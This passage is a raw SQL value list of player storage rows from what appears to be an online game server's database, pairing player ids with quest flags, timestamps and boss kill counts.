(7533, '65014', '-1'),
(7533, '65015', '-1'),
(7533, '65016', '-1'),
(7533, '65017', '-1'),
(7533, '65018', '-1'),
(7533, '65019', '-1'),
(7533, '65020', '-1'),
(7533, '65021', '-1'),
(7533, '65022', '-1'),
(7533, '65023', '-1'),
(7533, '65024', '-1'),
(7533, '65025', '-1'),
(7533, '65026', '-1'),
(7533, '65027', '-1'),
(7533, '65028', '-1'),
(7533, '65029', '-1'),
(7533, '65030', '-1'),
(7533, '65031', '-1'),
(7533, '65032', '-1'),
(7533, '65033', '-1'),
(7533, '65034', '-1'),
(7533, '65035', '-1'),
(7533, '65036', '-1'),
(7533, '65037', '-1'),
(7533, '65038', '-1'),
(7533, '65039', '-1'),
(7533, '65040', '-1'),
(7533, '65041', '-1'),
(7533, '65042', '-1'),
(7533, '65043', '-1'),
(7533, '65044', '-1'),
(7533, '65045', '-1'),
(7533, '65046', '-1'),
(7533, '65047', '-1'),
(7533, '65048', '-1'),
(7533, '65049', '-1'),
(7533, '65050', '-1'),
(7533, '65051', '-1'),
(7533, '65052', '-1'),
(7533, '65053', '-1'),
(7533, '65054', '-1'),
(7533, '65055', '-1'),
(7533, '65056', '-1'),
(7533, '65057', '-1'),
(7533, '65058', '-1'),
(7533, '65059', '-1'),
(7533, '65060', '-1'),
(7533, '65061', '-1'),
(7533, '65062', '-1'),
(7533, '65063', '-1'),
(7533, '65064', '-1'),
(7533, '65065', '-1'),
(7533, '65066', '-1'),
(7533, '65067', '-1'),
(7533, '65068', '-1'),
(7533, '65069', '-1'),
(7533, '65070', '-1'),
(7533, '65071', '-1'),
(7533, '65072', '-1'),
(7533, '65073', '-1'),
(7533, '65074', '-1'),
(7533, '65075', '-1'),
(7533, '65076', '-1'),
(7533, '65077', '-1'),
(7533, '65078', '-1'),
(7533, '65079', '-1'),
(7533, '65080', '-1'),
(7533, '65081', '-1'),
(7533, '65082', '-1'),
(7533, '65083', '-1'),
(7533, '65084', '-1'),
(7533, '65085', '-1'),
(7533, '65086', '-1'),
(7533, '65087', '-1'),
(7533, '65088', '-1'),
(7533, '65089', '-1'),
(7533, '65090', '-1'),
(7533, '65091', '-1'),
(7533, '65092', '-1'),
(7533, '65093', '-1'),
(7533, '65094', '-1'),
(7533, '65095', '-1'),
(7533, '65096', '-1'),
(7533, '65097', '-1'),
(7533, '65098', '-1'),
(7533, '65099', '-1'),
(7533, '65100', '-1'),
(7533, '65487', '0'),
(7533, '65511', '0'),
(7533, '65512', '0'),
(7533, '666', '1754245761'),
(7533, '678571', '0'),
(7533, '678623', '27'),
(7533, '678624', '64'),
(7533, '678633', '0'),
(7533, '678638', '0'),
(7533, '678639', '0'),
(7533, '678652', '2'),
(7533, '678670', '0'),
(7533, '678679', '1'),
(7533, '678695', '1'),
(7533, '678704', '0'),
(7533, '678705', '12'),
(7533, '678717', '2'),
(7533, '678721', '0'),
(7533, '678722', '0'),
(7533, '678723', '0'),
(7533, '678724', '1750745285'),
(7533, '678727', '1'),
(7533, '678771', '0'),
(7533, '678789', '0'),
(7533, '678795', '0'),
(7533, '678810', '0'),
(7533, '678811', '0'),
(7533, '678823', '0'),
(7533, '678824', '0'),
(7533, '678826', '0'),
(7533, '678853', '1'),
(7533, '678955', '0'),
(7533, '678957', '0'),
(7533, '678980', '0'),
(7533, '678982', '0'),
(7533, '678983', '0'),
(7533, '678985', '1'),
(7533, '678986', '1'),
(7533, '678997', '0'),
(7533, '678999', '0'),
(7533, '679014', '0'),
(7533, '679022', '0'),
(7533, '679027', '0'),
(7533, '679093', '1'),
(7533, '679100', '1'),
(7533, '679111', '1'),
(7533, '679112', '0'),
(7533, '679116', '0'),
(7533, '679118', '0'),
(7533, '679121', '0'),
(7533, '679128', '0'),
(7533, '679160', '0'),
(7533, '679164', '0'),
(7533, '679166', '0'),
(7533, '679167', '1751740037'),
(7533, '679173', '6'),
(7533, '679174', '20250625'),
(7533, '679175', '1'),
(7533, '679176', '1750863223'),
(7533, '679180', '0'),
(7533, '679181', '0'),
(7533, '679182', '0'),
(7533, '679183', '0'),
(7533, '679184', '0'),
(7533, '679185', '0'),
(7533, '679186', '0'),
(7533, '679202', '-1'),
(7533, '679203', '-1'),
(7533, '679204', '-1'),
(7533, '679205', '-1'),
(7533, '679207', '0'),
(7533, '679208', '0'),
(7533, '679220', '0'),
(7533, '679221', '0'),
(7533, '679222', '0'),
(7533, '679223', '0'),
(7533, '679224', '0'),
(7533, '679225', '0'),
(7533, '679226', '0'),
(7533, '679231', '0'),
(7533, '679242', '1'),
(7533, '679248', '0'),
(7533, '679251', '19'),
(7533, '679254', '0'),
(7533, '679255', '0'),
(7533, '679256', '0'),
(7533, '750000', '1'),
(7533, '785409', '1'),
(7533, '785410', '1750689405'),
(7533, '785413', '0'),
(7533, '785414', '0'),
(7533, '785415', '1'),
(7533, '785416', '1'),
(7533, '785417', '0'),
(7533, '785418', '1'),
(7533, '785419', '1'),
(7533, '785420', '1'),
(7533, '785421', '1'),
(7533, '785423', '0'),
(7533, '785427', '0'),
(7533, '785428', '0'),
(7533, '785432', '0'),
(7533, '872298', '4'),
(7533, '872299', '4'),
(7533, '872300', '0'),
(7533, '872301', '0'),
(7533, '872302', '0'),
(7533, '872303', '0'),
(7533, '872304', '0'),
(7533, '872305', '0'),
(7533, '872306', '0'),
(7533, '872307', '0'),
(7533, '872308', '0'),
(7533, '872309', '0'),
(7533, '872310', '0'),
(7533, '872311', '0'),
(7533, '872312', '0'),
(7533, '872313', '6'),
(7533, '872314', '0'),
(7533, '872315', '6'),
(7533, '872316', '0'),
(7533, '872317', '0'),
(7533, '872318', '0'),
(7533, '872319', '0'),
(7533, '872320', '0'),
(7533, '872321', '0'),
(7533, '872322', '0'),
(7533, '872323', '0'),
(7533, '872324', '0'),
(7533, '872326', '0'),
(7533, '872327', '0'),
(7533, '872328', '0'),
(7533, '872329', '0'),
(7533, '872330', '0'),
(7533, '872331', '30'),
(7533, '872332', '30'),
(7533, '872333', '50'),
(7533, '872334', '10'),
(7533, '872335', '29'),
(7533, '872336', '29'),
(7533, '872337', '1'),
(7533, '872338', '0'),
(7533, '872339', '0'),
(7533, '872340', '0'),
(7533, '872341', '0'),
(7533, '872342', '0'),
(7533, '872343', '0'),
(7533, '872344', '0'),
(7533, '872345', '0'),
(7533, '872346', '0'),
(7533, '872347', '1'),
(7533, '872348', '0'),
(7533, '872349', '0'),
(7533, '872350', '0'),
(7533, '872351', '0'),
(7533, '872352', '0'),
(7533, '872353', '0'),
(7533, '872354', '0'),
(7533, '879471', 'Admin'),
(7533, '879472', '#fc1303'),
(7533, '881024', '4'),
(7533, '881025', '2'),
(7533, '881026', '-1'),
(7533, 'arachnogar', '75'),
(7533, 'demontor', '1'),
(7533, 'emberflare', '10'),
(7533, 'expPots', '0'),
(7533, 'save', '1769880674'),
(7533, 'zushuka', '1'),
(7587, '', '0'),
(7587, '10001501', '3145731'),
(7587, '10001502', '7405571'),
(7587, '10002001', '4'),
(7587, '1500', '-1'),
(7587, '1501', '-1'),
(7587, '1502', '-1'),
(7587, '1503', '-1'),
(7587, '1504', '-1'),
(7587, '1505', '-1'),
(7587, '1506', '-1'),
(7587, '1507', '-1'),
(7587, '1508', '-1'),
(7587, '1509', '-1'),
(7587, '1510', '-1'),
(7587, '1511', '-1'),
(7587, '1512', '-1'),
(7587, '1513', '-1'),
(7587, '1514', '-1'),
(7587, '1515', '-1'),
(7587, '1516', '-1'),
(7587, '1517', '-1'),
(7587, '1518', '-1'),
(7587, '15181', '1751986120'),
(7587, '1519', '-1'),
(7587, '1520', '-1'),
(7587, '1521', '-1'),
(7587, '1522', '-1'),
(7587, '1523', '-1'),
(7587, '1524', '-1'),
(7587, '1525', '-1'),
(7587, '1526', '-1'),
(7587, '1527', '-1'),
(7587, '1528', '-1'),
(7587, '1529', '-1'),
(7587, '1530', '-1'),
(7587, '1531', '-1'),
(7587, '1532', '-1'),
(7587, '1533', '-1'),
(7587, '1534', '-1'),
(7587, '1535', '-1'),
(7587, '1536', '-1'),
(7587, '1537', '-1'),
(7587, '1538', '-1'),
(7587, '1539', '-1'),
(7587, '1540', '-1'),
(7587, '1541', '-1'),
(7587, '1542', '-1'),
(7587, '1543', '-1'),
(7587, '1544', '-1'),
(7587, '1545', '-1'),
(7587, '1546', '-1'),
(7587, '1547', '-1'),
(7587, '1548', '-1'),
(7587, '1549', '-1'),
(7587, '1550', '-1'),
(7587, '1551', '-1'),
(7587, '1552', '-1'),
(7587, '1553', '-1'),
(7587, '1554', '-1'),
(7587, '1555', '-1'),
(7587, '1556', '-1'),
(7587, '1557', '-1'),
(7587, '1558', '-1'),
(7587, '1559', '-1'),
(7587, '1560', '-1'),
(7587, '1561', '-1'),
(7587, '1562', '-1'),
(7587, '1563', '-1'),
(7587, '1564', '-1'),
(7587, '1565', '-1'),
(7587, '1566', '-1'),
(7587, '1567', '-1'),
(7587, '1568', '-1'),
(7587, '1569', '-1'),
(7587, '1570', '-1'),
(7587, '1571', '-1'),
(7587, '1572', '-1'),
(7587, '1573', '-1'),
(7587, '1574', '-1'),
(7587, '1575', '-1'),
(7587, '1576', '-1'),
(7587, '1577', '-1'),
(7587, '1578', '-1'),
(7587, '1579', '-1'),
(7587, '1580', '-1'),
(7587, '1581', '-1'),
(7587, '1582', '-1'),
(7587, '1583', '-1'),
(7587, '1584', '-1'),
(7587, '1585', '-1'),
(7587, '1586', '-1'),
(7587, '1587', '-1'),
(7587, '1588', '-1'),
(7587, '1589', '-1'),
(7587, '1590', '-1'),
(7587, '1591', '-1'),
(7587, '1592', '-1'),
(7587, '1593', '-1'),
(7587, '1594', '-1'),
(7587, '1595', '-1'),
(7587, '1596', '-1'),
(7587, '1597', '-1'),
(7587, '1598', '-1'),
(7587, '1599', '-1'),
(7587, '1600', '-1'),
(7587, '16101', '1750334734'),
(7587, '17011', '1751592418'),
(7587, '17099', '1750113119'),
(7587, '17100', '1751773160'),
(7587, '17101', '1751496207'),
(7587, '17105', '1752865779'),
(7587, '17106', '1751548821'),
(7587, '17108', '1750974179'),
(7587, '17109', '1769881632'),
(7587, '17125', '1769948628'),
(7587, '17565', '-1'),
(7587, '23113', '1756486574'),
(7587, '2500', '0'),
(7587, '318947', '0'),
(7587, '350201', '0'),
(7587, '350202', '0'),
(7587, '350203', '0'),
(7587, '350204', '0'),
(7587, '350205', '2'),
(7587, '350206', '0'),
(7587, '350207', '0'),
(7587, '350208', '0'),
(7587, '350209', '0'),
(7587, '350210', '0'),
(7587, '350211', '0'),
(7587, '350212', '0'),
(7587, '350213', '0'),
(7587, '350214', '0'),
(7587, '350215', '5'),
(7587, '350216', '0'),
(7587, '350217', '0'),
(7587, '350218', '0'),
(7587, '350219', '0'),
(7587, '350220', '0'),
(7587, '350221', '0'),
(7587, '350222', '0'),
(7587, '350223', '0'),
(7587, '350224', '0'),
(7587, '350225', '0'),
(7587, '350226', '0'),
(7587, '350227', '0'),
(7587, '350228', '0'),
(7587, '350229', '0'),
(7587, '378627', '1'),
(7587, '378628', '1'),
(7587, '378629', '1'),
(7587, '378631', '1'),
(7587, '378634', '1'),
(7587, '378640', '1'),
(7587, '378641', '1'),
(7587, '378643', '1'),
(7587, '38801', '01'),
(7587, '401110', '0'),
(7587, '401111', '0'),
(7587, '401112', '0'),
(7587, '401113', '0'),
(7587, '401114', '0'),
(7587, '401115', '0'),
(7587, '401116', '0'),
(7587, '401117', '0'),
(7587, '401220', '-1'),
(7587, '44771', '0'),
(7587, '474746', '0'),
(7587, '48951', '0'),
(7587, '48952', '0'),
(7587, '48953', '0'),
(7587, '48954', '0'),
(7587, '48955', '0'),
(7587, '48956', '0'),
(7587, '48957', '0'),
(7587, '48958', '0'),
(7587, '48959', '0'),
(7587, '48960', '0'),
(7587, '48961', '0'),
(7587, '48962', '0'),
(7587, '48963', '0'),
(7587, '48964', '0'),
(7587, '48965', '0'),
(7587, '48966', '0'),
(7587, '48967', '0'),
(7587, '48968', '0'),
(7587, '48969', '0'),
(7587, '48970', '0'),
(7587, '48971', '0'),
(7587, '48972', '0'),
(7587, '48973', '0'),
(7587, '48974', '0'),
(7587, '48975', '0'),
(7587, '48976', '0'),
(7587, '48977', '0'),
(7587, '48978', '0'),
(7587, '48979', '0'),
(7587, '48980', '0'),
(7587, '48981', '0'),
(7587, '48982', '0'),
(7587, '48983', '0'),
(7587, '48984', '0'),
(7587, '48985', '0'),
(7587, '48986', '0'),
(7587, '48987', '0'),
(7587, '48988', '0'),
(7587, '48989', '0'),
(7587, '48990', '0'),
(7587, '48991', '0'),
(7587, '48992', '0'),
(7587, '48993', '0'),
(7587, '48994', '0'),
(7587, '48995', '0'),
(7587, '48996', '0'),
(7587, '48997', '0'),
(7587, '48998', '0'),
(7587, '48999', '0'),
(7587, '49000', '0'),
(7587, '49001', '0'),
(7587, '49002', '0'),
(7587, '49003', '0'),
(7587, '49004', '0'),
(7587, '49005', '0'),
(7587, '49006', '0'),
(7587, '49007', '0'),
(7587, '49008', '0'),
(7587, '49009', '0'),
(7587, '49010', '0'),
(7587, '49011', '0'),
(7587, '49012', '0'),
(7587, '49013', '0'),
(7587, '49014', '0'),
(7587, '49015', '0'),
(7587, '49016', '0'),
(7587, '49017', '0'),
(7587, '49018', '0'),
(7587, '49019', '0'),
(7587, '49020', '0'),
(7587, '49021', '0'),
(7587, '49022', '0'),
(7587, '49023', '0'),
(7587, '49024', '0'),
(7587, '49025', '0'),
(7587, '49026', '0'),
(7587, '49027', '0'),
(7587, '49028', '0'),
(7587, '49029', '0'),
(7587, '49030', '0'),
(7587, '49031', '0'),
(7587, '49032', '0'),
(7587, '49033', '0'),
(7587, '49034', '0'),
(7587, '49035', '0'),
(7587, '49036', '0'),
(7587, '49037', '0'),
(7587, '49038', '0'),
(7587, '49039', '0'),
(7587, '49040', '0'),
(7587, '49041', '0'),
(7587, '49042', '0'),
(7587, '49043', '0'),
(7587, '49044', '0'),
(7587, '49045', '0'),
(7587, '49046', '0'),
(7587, '49047', '0'),
(7587, '49048', '0'),
(7587, '49049', '0'),
(7587, '49050', '0'),
(7587, '54756', '{}'),
(7587, '578158', '-1'),
(7587, '65000', '-1'),
(7587, '65001', '-1'),
(7587, '65002', '-1'),
(7587, '65003', '-1'),
(7587, '65004', '-1'),
(7587, '65005', '-1'),
(7587, '65006', '-1'),
(7587, '65007', '-1'),
(7587, '65008', '-1'),
(7587, '65009', '-1'),
(7587, '65010', '-1'),
(7587, '65011', '-1'),
(7587, '65012', '-1'),
(7587, '65013', '-1'),
(7587, '65014', '-1'),
(7587, '65015', '-1'),
(7587, '65016', '-1'),
(7587, '65017', '-1'),
(7587, '65018', '-1'),
(7587, '65019', '-1'),
(7587, '65020', '-1'),
(7587, '65021', '-1'),
(7587, '65022', '-1'),
(7587, '65023', '-1'),
(7587, '65024', '-1'),
(7587, '65025', '-1'),
(7587, '65026', '-1'),
(7587, '65027', '-1'),
(7587, '65028', '-1'),
(7587, '65029', '-1'),
(7587, '65030', '-1'),
(7587, '65031', '-1'),
(7587, '65032', '-1'),
(7587, '65033', '-1'),
(7587, '65034', '-1'),
(7587, '65035', '-1'),
(7587, '65036', '-1'),
(7587, '65037', '-1'),
(7587, '65038', '-1'),
(7587, '65039', '-1'),
(7587, '65040', '-1'),
(7587, '65041', '-1'),
(7587, '65042', '-1'),
(7587, '65043', '-1'),
(7587, '65044', '-1'),
(7587, '65045', '-1'),
(7587, '65046', '-1'),
(7587, '65047', '-1'),
(7587, '65048', '-1'),
(7587, '65049', '-1'),
(7587, '65050', '-1'),
(7587, '65051', '-1'),
(7587, '65052', '-1'),
(7587, '65053', '-1'),
(7587, '65054', '-1'),
(7587, '65055', '-1'),
(7587, '65056', '-1'),
(7587, '65057', '-1'),
(7587, '65058', '-1'),
(7587, '65059', '-1'),
(7587, '65060', '-1'),
(7587, '65061', '-1'),
(7587, '65062', '-1'),
(7587, '65063', '-1'),
(7587, '65064', '-1'),
(7587, '65065', '-1'),
(7587, '65066', '-1'),
(7587, '65067', '-1'),
(7587, '65068', '-1'),
(7587, '65069', '-1'),
(7587, '65070', '-1'),
(7587, '65071', '-1'),
(7587, '65072', '-1'),
(7587, '65073', '-1'),
(7587, '65074', '-1'),
(7587, '65075', '-1'),
(7587, '65076', '-1'),
(7587, '65077', '-1'),
(7587, '65078', '-1'),
(7587, '65079', '-1'),
(7587, '65080', '-1'),
(7587, '65081', '-1'),
(7587, '65082', '-1'),
(7587, '65083', '-1'),
(7587, '65084', '-1'),
(7587, '65085', '-1'),
(7587, '65086', '-1'),
(7587, '65087', '-1'),
(7587, '65088', '-1'),
(7587, '65089', '-1'),
(7587, '65090', '-1'),
(7587, '65091', '-1'),
(7587, '65092', '-1'),
(7587, '65093', '-1'),
(7587, '65094', '-1'),
(7587, '65095', '-1'),
(7587, '65096', '-1'),
(7587, '65097', '-1'),
(7587, '65098', '-1'),
(7587, '65099', '-1'),
(7587, '65100', '-1'),
(7587, '65479', '0'),
(7587, '65480', '0'),
(7587, '65482', '0'),
(7587, '65483', '0'),
(7587, '65485', '0'),
(7587, '65486', '0'),
(7587, '65487', '0'),
(7587, '65489', '0'),
(7587, '65492', '0'),
(7587, '65493', '0'),
(7587, '65494', '0'),
(7587, '65495', '0'),
(7587, '65496', '0'),
(7587, '65497', '0'),
(7587, '65498', '0'),
(7587, '65503', '0'),
(7587, '65504', '0'),
(7587, '65507', '0'),
(7587, '65508', '0'),
(7587, '65509', '0'),
(7587, '65511', '0'),
(7587, '65512', '0'),
(7587, '65514', '0'),
(7587, '65515', '0'),
(7587, '65521', '0'),
(7587, '65528', '0'),
(7587, '65532', '0'),
(7587, '65533', '0'),
(7587, '65535', '0'),
(7587, '65536', '0'),
(7587, '65538', '0'),
(7587, '65542', '0'),
(7587, '65544', '0'),
(7587, '65545', '0'),
(7587, '65546', '0'),
(7587, '65548', '0'),
(7587, '666', '1755093449'),
(7587, '678542', '1'),
(7587, '678544', '1'),
(7587, '678558', '1'),
(7587, '678565', '1'),
(7587, '678568', '1'),
(7587, '678569', '1'),
(7587, '678570', '1'),
(7587, '678571', '1'),
(7587, '678575', '1'),
(7587, '678577', '1'),
(7587, '678580', '1'),
(7587, '678606', '1'),
(7587, '678607', '1'),
(7587, '678608', '1'),
(7587, '678618', '1'),
(7587, '678623', '21'),
(7587, '678624', '563'),
(7587, '678625', '1752198415'),
(7587, '678626', '1751070816'),
(7587, '678627', '0'),
(7587, '678628', '1752198412'),
(7587, '678629', '1'),
(7587, '678633', '1'),
(7587, '678638', '0'),
(7587, '678639', '0'),
(7587, '678670', '0'),
(7587, '678683', '1'),
(7587, '678695', '1'),
(7587, '678704', '0'),
(7587, '678705', '105'),
(7587, '678717', '2'),
(7587, '678721', '0'),
(7587, '678722', '0'),
(7587, '678723', '0'),
(7587, '678724', '1769883460'),
(7587, '678727', '1'),
(7587, '678750', '1'),
(7587, '678771', '0'),
(7587, '678795', '0'),
(7587, '678810', '0'),
(7587, '678811', '0'),
(7587, '678823', '0'),
(7587, '678824', '0'),
(7587, '678853', '1'),
(7587, '678955', '3380'),
(7587, '678957', '0'),
(7587, '678980', '0'),
(7587, '678982', '0'),
(7587, '678983', '0'),
(7587, '678985', '0'),
(7587, '678997', '0'),
(7587, '678999', '0'),
(7587, '679002', '1'),
(7587, '679011', '1'),
(7587, '679014', '0'),
(7587, '679022', '0'),
(7587, '679027', '0'),
(7587, '679093', '1'),
(7587, '679100', '1'),
(7587, '679111', '1'),
(7587, '679112', '0'),
(7587, '679116', '0'),
(7587, '679118', '0'),
(7587, '679121', '0'),
(7587, '679128', '0'),
(7587, '679133', '1752122152'),
(7587, '679135', '1751989033'),
(7587, '679142', '-1'),
(7587, '679143', '-1'),
(7587, '679144', '-1'),
(7587, '679145', '-1'),
(7587, '679160', '0'),
(7587, '679166', '0'),
(7587, '679167', '1751934084'),
(7587, '679173', '0'),
(7587, '679174', '0'),
(7587, '679175', '0'),
(7587, '679176', '0'),
(7587, '679180', '0'),
(7587, '679181', '0'),
(7587, '679182', '0'),
(7587, '679183', '0'),
(7587, '679184', '0'),
(7587, '679185', '0'),
(7587, '679186', '0'),
(7587, '679187', '0'),
(7587, '679188', '0'),
(7587, '679189', '0'),
(7587, '679202', '-1'),
(7587, '679203', '-1'),
(7587, '679204', '1750906502'),
(7587, '679205', '-1'),
(7587, '679206', '1'),
(7587, '679207', '0'),
(7587, '679208', '0'),
(7587, '679220', '32'),
(7587, '679221', '0'),
(7587, '679222', '0'),
(7587, '679223', '0'),
(7587, '679224', '3'),
(7587, '679225', '4'),
(7587, '679226', '4'),
(7587, '679228', '1'),
(7587, '679229', '1'),
(7587, '679231', '0'),
(7587, '679233', '-1'),
(7587, '679234', '-1'),
(7587, '679235', '13468'),
(7587, '679242', '1'),
(7587, '679243', '2'),
(7587, '679244', '1752009703'),
(7587, '679248', '5'),
(7587, '679251', '-1'),
(7587, '679252', '1751815363'),
(7587, '679253', '1751815363'),
(7587, '679254', '0'),
(7587, '679255', '15'),
(7587, '679256', '0'),
(7587, '679258', '1'),
(7587, '750000', '-1'),
(7587, '785409', '1'),
(7587, '785410', '1751775554'),
(7587, '785412', '-1'),
(7587, '785413', '0'),
(7587, '785414', '0'),
(7587, '785420', '1'),
(7587, '785421', '1'),
(7587, '785423', '0'),
(7587, '785427', '0'),
(7587, '785428', '0'),
(7587, '785430', '1752283099'),
(7587, '785432', '0'),
(7587, '8288', '1'),
(7587, '8289', '1'),
(7587, '8290', '1'),
(7587, '8291', '1'),
(7587, '872298', '67'),
(7587, '872299', '99917'),
(7587, '872300', '0'),
(7587, '872301', '0'),
(7587, '872302', '0'),
(7587, '872303', '0'),
(7587, '872304', '0'),
(7587, '872305', '0'),
(7587, '872306', '0'),
(7587, '872307', '0'),
(7587, '872308', '0'),
(7587, '872309', '0'),
(7587, '872310', '0'),
(7587, '872311', '0'),
(7587, '872312', '0'),
(7587, '872313', '6'),
(7587, '872314', '0'),
(7587, '872315', '6'),
(7587, '872316', '0'),
(7587, '872317', '0'),
(7587, '872318', '0'),
(7587, '872319', '0'),
(7587, '872320', '0'),
(7587, '872321', '0'),
(7587, '872322', '0'),
(7587, '872323', '0'),
(7587, '872324', '0'),
(7587, '872326', '0'),
(7587, '872327', '0'),
(7587, '872328', '0'),
(7587, '872329', '0'),
(7587, '872330', '0'),
(7587, '872331', '30'),
(7587, '872332', '30'),
(7587, '872333', '50'),
(7587, '872334', '10'),
(7587, '872335', '29'),
(7587, '872336', '29'),
(7587, '872337', '1'),
(7587, '872338', '0'),
(7587, '872339', '0'),
(7587, '872340', '0'),
(7587, '872341', '0'),
(7587, '872342', '0'),
(7587, '872343', '0'),
(7587, '872344', '0'),
(7587, '872345', '0'),
(7587, '872346', '0'),
(7587, '872347', '1'),
(7587, '872348', '0'),
(7587, '872349', '0'),
(7587, '872350', '0'),
(7587, '872351', '0'),
(7587, '872352', '0'),
(7587, '872353', '0'),
(7587, '872354', '0'),
(7587, '879450', '[1,2,3,4,5,6,7,8,9,10,11]'),
(7587, '879471', 'Admin'),
(7587, '879472', '#fc1303'),
(7587, '881024', '4'),
(7587, '881025', '2'),
(7587, '881026', '-1'),
(7587, '99902', '1751773082'),
(7587, 'actors power', '5'),
(7587, 'alpha ape', '6'),
(7587, 'ancient fungus', '2'),
(7587, 'arcane pulsator', '1'),
(7587, 'ashee', '6'),
(7587, 'blackbeard the ruthless', '2'),
(7587, 'blizzardbane', '11'),
(7587, 'cerberus', '1'),
(7587, 'death mage', '8'),
(7587, 'demodras', '2'),
(7587, 'demon visco', '1'),
(7587, 'demontor', '5'),
(7587, 'devil man', '2'),
(7587, 'dracola', '1'),
(7587, 'easter bunny', '3'),
(7587, 'ebon tidecaller', '1'),
(7587, 'eldritchbane', '1'),
(7587, 'elemental dynamo', '2'),
(7587, 'emberflare', '1'),
(7587, 'expPots', '0'),
(7587, 'flamewrath', '1'),
(7587, 'freegoiz', '1'),
(7587, 'frostbite', '2'),
(7587, 'furyosa', '5'),
(7587, 'ghazbaran', '4'),
(7587, 'glooth bomb', '2'),
(7587, 'gorvash', '1'),
(7587, 'grand slime', '252'),
(7587, 'incendrax', '1'),
(7587, 'infectanus', '1'),
(7587, 'ise', '11'),
(7587, 'jungle core', '1'),
(7587, 'lizard high guard', '5'),
(7587, 'lootTip', '1'),
(7587, 'luminarach', '1'),
(7587, 'manta ray', '1'),
(7587, 'mystic conductor', '2'),
(7587, 'nyx', '1'),
(7587, 'oozethorn', '2'),
(7587, 'orcaruz', '1'),
(7587, 'orshabaal', '1'),
(7587, 'savage king', '4'),
(7587, 'save', '1769948735'),
(7587, 'senkken', '1'),
(7587, 'snorlax', '5'),
(7587, 'soulshatter colossus', '1'),
(7587, 'toxarion', '2'),
(7587, 'ugly', '1'),
(7587, 'varkolyn leader', '2'),
(7587, 'velor', '4'),
(7587, 'virulash', '2'),
(7587, 'ward barbarian', '2'),
(7587, 'zarabustor', '1'),
(7587, 'zushuka', '2'),
(373082, '', '0'),
(373082, '1500', '-1'),
(373082, '1501', '-1'),
(373082, '1502', '-1'),
(373082, '1503', '-1'),
(373082, '1504', '-1'),
(373082, '1505', '-1'),
(373082, '1506', '-1'),
(373082, '1507', '-1'),
(373082, '1508', '-1'),
(373082, '1509', '-1'),
(373082, '1510', '-1'),
(373082, '1511', '-1'),
(373082, '1512', '-1'),
(373082, '1513', '-1'),
(373082, '1514', '-1'),
(373082, '1515', '-1'),
(373082, '1516', '-1'),
(373082, '1517', '-1'),
(373082, '1518', '-1'),
(373082, '1519', '-1'),
(373082, '1520', '-1'),
(373082, '1521', '-1'),
(373082, '1522', '-1'),
(373082, '1523', '-1'),
(373082, '1524', '-1'),
(373082, '1525', '-1'),
(373082, '1526', '-1'),
(373082, '1527', '-1'),
(373082, '1528', '-1'),
(373082, '1529', '-1'),
(373082, '1530', '-1'),
(373082, '1531', '-1'),
(373082, '1532', '-1'),
(373082, '1533', '-1'),
(373082, '1534', '-1'),
(373082, '1535', '-1'),
(373082, '1536', '-1'),
(373082, '1537', '-1'),
(373082, '1538', '-1'),
(373082, '1539', '-1'),
(373082, '1540', '-1'),
(373082, '1541', '-1'),
(373082, '1542', '-1'),
(373082, '1543', '-1'),
(373082, '1544', '-1'),
(373082, '1545', '-1'),
(373082, '1546', '-1'),
(373082, '1547', '-1'),
(373082, '1548', '-1'),
(373082, '1549', '-1'),
(373082, '1550', '-1'),
(373082, '1551', '-1'),
(373082, '1552', '-1'),
(373082, '1553', '-1'),
(373082, '1554', '-1'),
(373082, '1555', '-1'),
(373082, '1556', '-1'),
(373082, '1557', '-1'),
(373082, '1558', '-1'),
(373082, '1559', '-1'),
(373082, '1560', '-1'),
(373082, '1561', '-1'),
(373082, '1562', '-1'),
(373082, '1563', '-1'),
(373082, '1564', '-1'),
(373082, '1565', '-1'),
(373082, '1566', '-1'),
(373082, '1567', '-1'),
(373082, '1568', '-1'),
(373082, '1569', '-1'),
(373082, '1570', '-1'),
(373082, '1571', '-1'),
(373082, '1572', '-1'),
(373082, '1573', '-1'),
(373082, '1574', '-1'),
(373082, '1575', '-1'),
(373082, '1576', '-1'),
(373082, '1577', '-1'),
(373082, '1578', '-1'),
(373082, '1579', '-1'),
(373082, '1580', '-1'),
(373082, '1581', '-1'),
(373082, '1582', '-1'),
(373082, '1583', '-1'),
(373082, '1584', '-1'),
(373082, '1585', '-1'),
(373082, '1586', '-1'),
(373082, '1587', '-1'),
(373082, '1588', '-1'),
(373082, '1589', '-1'),
(373082, '1590', '-1'),
(373082, '1591', '-1'),
(373082, '1592', '-1'),
(373082, '1593', '-1'),
(373082, '1594', '-1'),
(373082, '1595', '-1'),
(373082, '1596', '-1'),
(373082, '1597', '-1'),
(373082, '1598', '-1'),
(373082, '1599', '-1'),
(373082, '1600', '-1'),
(373082, '17011', '1750108627'),
(373082, '17099', '1749835622'),
(373082, '17100', '1750205969'),
(373082, '17105', '1749943885'),
(373082, '17106', '1756249242'),
(373082, '17108', '1756249219'),
(373082, '17109', '1756249226'),
(373082, '17125', '1769881558'),
(373082, '17565', '-1'),
(373082, '2500', '0'),
(373082, '318947', '0'),
(373082, '318948', '[440,521]'),
(373082, '350201', '0'),
(373082, '350202', '0'),
(373082, '350203', '0'),
(373082, '350204', '0'),
(373082, '350205', '0'),
(373082, '350206', '0'),
(373082, '350207', '0'),
(373082, '350208', '0'),
(373082, '350209', '0'),
(373082, '350210', '0'),
(373082, '350211', '0'),
(373082, '350212', '0'),
(373082, '350213', '0'),
(373082, '350214', '0'),
(373082, '350215', '0'),
(373082, '350216', '0'),
(373082, '350217', '0'),
(373082, '350218', '0'),
(373082, '350219', '0'),
(373082, '350220', '0'),
(373082, '350221', '0'),
(373082, '350222', '0'),
(373082, '350223', '0'),
(373082, '350224', '0'),
(373082, '350225', '0'),
(373082, '350226', '0'),
(373082, '350227', '0'),
(373082, '350228', '0'),
(373082, '350229', '0'),
(373082, '378627', '1'),
(373082, '378628', '1'),
(373082, '378629', '1'),
(373082, '38801', '31'),
(373082, '401110', '0'),
(373082, '401111', '0'),
(373082, '401112', '0'),
(373082, '401113', '60'),
(373082, '401114', '0'),
(373082, '401115', '0'),
(373082, '401116', '0'),
(373082, '401117', '0'),
(373082, '401120', '0'),
(373082, '401220', '14008'),
(373082, '44649', '1750205223'),
(373082, '44771', '0'),
(373082, '474746', '0'),
(373082, '48951', '0'),
(373082, '48952', '0'),
(373082, '48953', '0'),
(373082, '48954', '0'),
(373082, '48955', '0'),
(373082, '48956', '0'),
(373082, '48957', '0'),
(373082, '48958', '0'),
(373082, '48959', '0'),
(373082, '48960', '0'),
(373082, '48961', '0'),
(373082, '48962', '0'),
(373082, '48963', '0'),
(373082, '48964', '0'),
